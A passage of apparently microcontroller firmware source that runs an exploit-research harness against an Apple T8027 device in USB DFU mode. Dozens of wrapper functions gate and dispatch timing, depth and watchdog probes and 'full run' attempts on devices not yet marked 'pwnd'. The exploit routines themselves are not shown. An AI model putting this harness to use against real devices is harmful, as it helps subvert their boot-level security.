        printf("T8027SHIFTDEPTHBOUNDARY stage_rc=%d reset_rc=-99 delay_us=%lu\n",
               stage_rc, (unsigned long)delay_us);
        return stage_rc;
    }

    if (delay_us != 0) busy_wait_us_32(delay_us);
    const int reset_rc = usb_bus_reset_open_ep0();
    const int reset2_rc = reset_rc == 0 ? usb_bus_reset_open_ep0() : -99;
    const int reset3_rc = reset2_rc == 0 ? usb_bus_reset_open_ep0() : -99;
    printf("T8027SHIFTDEPTHBOUNDARY stage_rc=0 reset_rc=%d reset2_rc=%d "
           "reset3_rc=%d delay_us=%lu\n", reset_rc, reset2_rc, reset3_rc,
           (unsigned long)delay_us);
    if (reset_rc != 0) return reset_rc;
    if (reset2_rc != 0) return reset2_rc;
    if (reset3_rc != 0) return reset3_rc;

    const uint32_t descriptor_start_us = time_us_32();
    uint16_t identified_cpid = 0;
    bool identified_pwnd = false;
    const int descriptor_rc = device_identify(
        &identified_cpid, &identified_pwnd);
    const uint32_t descriptor_elapsed_us =
        time_us_32() - descriptor_start_us;
    const unsigned dp = !gpio_get(12);
    const unsigned dm = !gpio_get(13);
    printf("T8027POSTLOCKREFDESCRIPTOR rc=%d vid=0x%04x pid=0x%04x "
           "length=%u elapsed_us=%lu line=%u\n",
           descriptor_rc, descriptor_rc == 0 ? 0x05ac : 0,
           descriptor_rc == 0 ? 0x1227 : 0,
           descriptor_rc == 0 ? 18 : 0,
           (unsigned long)descriptor_elapsed_us,
           (dm << 1) | dp);
    printf("T8027POSTLOCKREFIDENTIFY rc=%d cpid=0x%04x pwnd=%s\n",
           descriptor_rc, identified_cpid,
           identified_pwnd ? "yes" : "no");
    return descriptor_rc;
}

int usbliter8RunT8027ShiftDepthWrite(UsbLiter8Device &device,
                                     uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_depth_write_oracle(critical_depth);
}

int usbliter8RunT8027ShiftDepthWriteUpper(UsbLiter8Device &device,
                                          uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_depth_write_upper_oracle(critical_depth);
}

int usbliter8RunT8027ShiftDepthWriteUpperFast(UsbLiter8Device &device,
                                              uint32_t critical_depth,
                                              uint32_t abort_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_depth_write_upper_fast_oracle(
        critical_depth, abort_sof_phase_us);
}

int usbliter8RunT8027ShiftDepthGetstateUpperFast(
        UsbLiter8Device &device, uint32_t critical_depth,
        uint32_t abort_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_depth_getstate_upper_fast_oracle(
        critical_depth, abort_sof_phase_us);
}

int usbliter8RunT8027ShiftNativeUpperFast(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_upper_fast_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeUpperFastNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_upper_fast_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeUpperWideNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_upper_wide_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerWideNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_wide_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeUpperWideInNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_upper_wide_in_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerWideInNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_wide_in_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeUpperWideInWakeNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_upper_wide_in_wake_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerWideInWakeNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_wide_in_wake_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeUpperWideInWakeEdgeNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_upper_wide_in_wake_edge_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerWideInWakeEdgeNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_wide_in_wake_edge_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerWideInWakeDepthNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_wide_in_wake_depth_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerWideInGetstateDepthNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_wide_in_getstate_depth_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerFullContextWakeNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_full_context_wake_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerCoordinateNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_coordinate_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerCoordinatePauseNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_coordinate_pause_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027FullLowerCoordinateRecovered(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t lockref_pre_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_recovered(
        abort_sof_phase_us, lockref_pre_us);
}

int usbliter8RunT8027FullLowerCoordinateEarlyRaw(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_early_raw();
}

int usbliter8RunT8027FullLowerCoordinateEarlyRawZero(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_early_raw_zero();
}

int usbliter8RunT8027FullLowerCoordinateEarlyRawNarrow(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_early_raw_narrow();
}

int usbliter8RunT8027FullLowerCoordinateEarlyRawThree(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_early_raw_three();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyRawThree(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_raw_three();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyCanonical4(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_canonical4();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyCanonical4IrqLive(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_canonical4_irq_live();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyCanonical4Timer(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_canonical4_timer();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyTimerWatchdog(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_timer_watchdog();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyTimerCompressed(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_timer_compressed();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyTimerPredepth(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_timer_predepth();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyTimerBootstrapPredepth(
        UsbLiter8Device &device, uint32_t post_abort_quiet_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_timer_bootstrap_predepth(
        post_abort_quiet_us);
}

int usbliter8RunT8027State6BootstrapPredepthAbortResetProbe(
        UsbLiter8Device &device, bool prearm_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_state6_bootstrap_predepth_abort_reset(prearm_depth);
}

int usbliter8RunT8027State6BootstrapPredepthWatchdogProbe(
        UsbLiter8Device &device, bool prearm_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_state6_bootstrap_predepth_watchdog(prearm_depth);
}

int usbliter8RunT8027State6BootstrapPredepthControlWatchdogProbe(
        UsbLiter8Device &device, bool prearm_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_state6_bootstrap_predepth_control_watchdog(
        prearm_depth);
}

int usbliter8RunT8027UsbTaskDepthWatchdogProbe(
        UsbLiter8Device &device, bool signed_invalid) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_watchdog(signed_invalid);
}

int usbliter8RunT8027UsbTaskDepthStallConsumerProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_stall_consumer(return_control);
}

int usbliter8RunT8027UsbTaskDepthLiveConsumerProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_consumer(return_control);
}

int usbliter8RunT8027UsbTaskDepthLiveSetupConsumerProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_setup_consumer(return_control);
}

int usbliter8RunT8027UsbTaskDepthLiveOutZlpConsumerProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_out_zlp_consumer(return_control);
}

int usbliter8RunT8027UsbTaskDepthLiveOutZlpStallConsumerProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_out_zlp_stall_consumer(
        return_control);
}

int usbliter8RunT8027UsbTaskDepthLiveOutZlpDataControlProbe(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_out_zlp_data_control();
}

int usbliter8RunT8027UsbTaskDepthLiveOutZlpDrainControlProbe(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_out_zlp_drain_control();
}

int usbliter8RunT8027UsbTaskDepthLiveOutZlpDrainRetryControlProbe(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_out_zlp_drain_retry_control();
}

int usbliter8RunT8027UsbTaskDepthLiveSafeGetstateControlProbe(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_safe_getstate_control();
}

int usbliter8RunT8027UsbTaskDepthLiveDelayedRawGetstateControlProbe(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_delayed_raw_getstate_control();
}

int usbliter8RunT8027UsbTaskDepthLivePacedRawGetstateControlProbe(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027UsbTaskDepthLiveAllocatorSlackGetstateControlProbe(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027UsbTaskDepthLivePreservingRejectConsumerProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_live_preserving_reject_consumer(
        return_control);
}

int usbliter8RunT8027UsbTaskUpperDepthWatchdogProbe(
        UsbLiter8Device &device, bool signed_invalid) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_upper_depth_watchdog(signed_invalid);
}

int usbliter8RunT8027UsbTaskDepthResetWatchdogProbe(
        UsbLiter8Device &device, bool signed_invalid) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_reset_watchdog(signed_invalid);
}

int usbliter8RunT8027String1PointerProbe(
        UsbLiter8Device &device, bool zero_pointer, bool post_reset) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_string1_pointer_write(zero_pointer, post_reset);
}

int usbliter8RunT8027TaskDepthRawRead(
        UsbLiter8Device &device, uint32_t candidate) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_task_depth_raw_read(candidate);
}

int usbliter8RunT8027TaskDepthRawReadControl(
        UsbLiter8Device &device, bool local_ep0_reopen) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_task_depth_raw_read_control(local_ep0_reopen);
}

int usbliter8RunT8027TaskDepthKnownPointerOracle(
        UsbLiter8Device &device, bool sacrificial_getstate) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_task_depth_known_pointer_oracle(sacrificial_getstate);
}

int usbliter8RunT8027String1PointerCanonical4Probe(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_string1_pointer_canonical4();
}

int usbliter8RunT8027Canonical4DamageProbe(
        UsbLiter8Device &device, uint32_t count) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd || count > 26000) return -2;
    return t8027_probe_canonical4_damage(count);
}

int usbliter8RunT8027Canonical4HeaderControl(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_canonical4_header_control();
}

int usbliter8RunT8027Canonical4FinalZlp(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_canonical4_final_zlp();
}

int usbliter8RunT8027Canonical4FinalZlpReset(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_canonical4_final_zlp_reset();
}

int usbliter8RunT8027Canonical4HoldDelay743(
        UsbLiter8Device &device, uint32_t delay_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd || delay_us > 100) return -2;
    return t8027_probe_canonical4_hold_delay743(delay_us);
}

int usbliter8RunT8027Canonical4FinalOutZlp(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_canonical4_final_out_zlp();
}

int usbliter8RunT8027FullLowerCoordinateState6EarlyTimerDfuAlias(
        UsbLiter8Device &device, uint32_t lockref_pre_us,
        bool complete_abort_status, bool preserve_runtime_task) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_state6_early_timer_dfu_alias(
        lockref_pre_us, complete_abort_status, preserve_runtime_task);
}

int usbliter8RunT8027FullLowerCoordinateEarlyRawThreeCensus(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_early_raw_three_census();
}

int usbliter8RunT8027FullLowerCoordinateEarlyRawStackSkip(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_early_raw_stack_skip();
}

int usbliter8RunT8027FullLowerCoordinateEarlyRawInterleave400(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_early_raw_interleave400();
}

int usbliter8RunT8027FullLowerCoordinateEarlyRawSparse4(
        UsbLiter8Device &device, uint32_t four_count) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_early_raw_sparse4(four_count);
}

int usbliter8RunT8027FullLowerCoordinateUpstream(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_upstream();
}

int usbliter8RunT8027FullLowerCoordinateUpstreamRaw(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_upstream_raw();
}

int usbliter8RunT8027FullLowerCoordinateUpstreamRawSync(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_upstream_raw_sync();
}

int usbliter8RunT8027FullLowerCoordinateUpstreamRawThreeCensus(
        UsbLiter8Device &device, uint32_t reset_recovery_ms,
        uint32_t long_sof_extra_frames, uint32_t lockref_sof_phase_us,
        bool prelockref_wake, bool prelockref_wake_edge,
        bool preserve_runtime_task, bool direct_panic_counter,
        bool direct_main_depth, bool direct_main_state6,
        bool semantic_control_abort, bool raw_in_kick,
        bool state6_prelockref_wake, bool state6_early_no_reset) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_upstream_raw_three_census(
        reset_recovery_ms, long_sof_extra_frames, lockref_sof_phase_us,
        prelockref_wake, prelockref_wake_edge, preserve_runtime_task,
        direct_panic_counter, direct_main_depth, direct_main_state6,
        semantic_control_abort, raw_in_kick, state6_prelockref_wake,
        state6_early_no_reset);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamRawCanonical4Census(
        UsbLiter8Device &device, uint32_t reset_recovery_ms,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_upstream_raw_canonical4_census(
        reset_recovery_ms, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamRawCanonical4Full(
        UsbLiter8Device &device, uint32_t reset_recovery_ms,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_upstream_raw_canonical4_full(
        reset_recovery_ms, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamRawCanonical4FullUs(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_upstream_raw_canonical4_full_us(
        reset_recovery_us, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamControlCanonical4FullUs(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_upstream_control_canonical4_full_us(
            reset_recovery_us, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamControlStatusCanonical4FullUs(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_upstream_control_status_canonical4_full_us(
            reset_recovery_us, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamControlStatusCanonical4FullUsWatchdog(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_upstream_control_status_canonical4_full_us_watchdog(
            reset_recovery_us, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamControlStatusCanonical4FullUsWatchdogDelay(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t status_edge_delay_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_upstream_control_status_canonical4_full_us_watchdog_delay(
            reset_recovery_us, lockref_sof_phase_us, status_edge_delay_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamControlStatusCanonical4FullUsWatchdogControl(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_upstream_control_status_canonical4_full_us_watchdog_control(
            reset_recovery_us, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamRawCanonical4FullUsWatchdog(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_upstream_raw_canonical4_full_us_watchdog(
            reset_recovery_us, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateUpstreamRawCanonical4FullUsWatchdogControl(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_upstream_raw_canonical4_full_us_watchdog_control(
            reset_recovery_us, lockref_sof_phase_us);
}

int usbliter8RunT8027FullLowerCoordinateCanonicalDepthResetProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, bool signed_invalid) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_canonical_depth_reset_probe(
        reset_recovery_us, lockref_sof_phase_us, signed_invalid);
}

int usbliter8RunT8027FullLowerCoordinateAwakeSentinelNoResetProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, bool signed_invalid) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_awake_sentinel_no_reset_probe(
        reset_recovery_us, lockref_sof_phase_us, signed_invalid);
}

int usbliter8RunT8027FullLowerCoordinateContextSafeAwakeSentinelNoResetProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, bool signed_invalid,
        bool preserve_runtime_task, bool depth_only) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_context_safe_awake_sentinel_no_reset_probe(
            reset_recovery_us, lockref_sof_phase_us, signed_invalid,
            preserve_runtime_task, depth_only);
}

int usbliter8RunT8027FullLowerCoordinatePostcontextDepthProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t postcontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_postcontext_depth_probe(
        reset_recovery_us, lockref_sof_phase_us, postcontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinatePostcontextWakeDepthProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t postcontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_postcontext_wake_depth_probe(
        reset_recovery_us, lockref_sof_phase_us, postcontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinatePrecontextWakeDepthProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_precontext_wake_depth_probe(
        reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinatePrecontextFreshDepthProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_precontext_fresh_depth_probe(
        reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinatePrecontextFreshPostresetDepthProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t postcontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_precontext_fresh_postreset_depth_probe(
        reset_recovery_us, lockref_sof_phase_us, postcontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinatePrecontextFreshPostresetPreserveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t postcontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_precontext_fresh_postreset_preserve_probe(
        reset_recovery_us, lockref_sof_phase_us, postcontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateSuspendResumePreserveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t suspend_idle_target_us,
        uint32_t idle_to_context_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_suspend_resume_preserve_probe(
        reset_recovery_us, lockref_sof_phase_us, suspend_idle_target_us,
        idle_to_context_delay_us, target_depth_one);
}

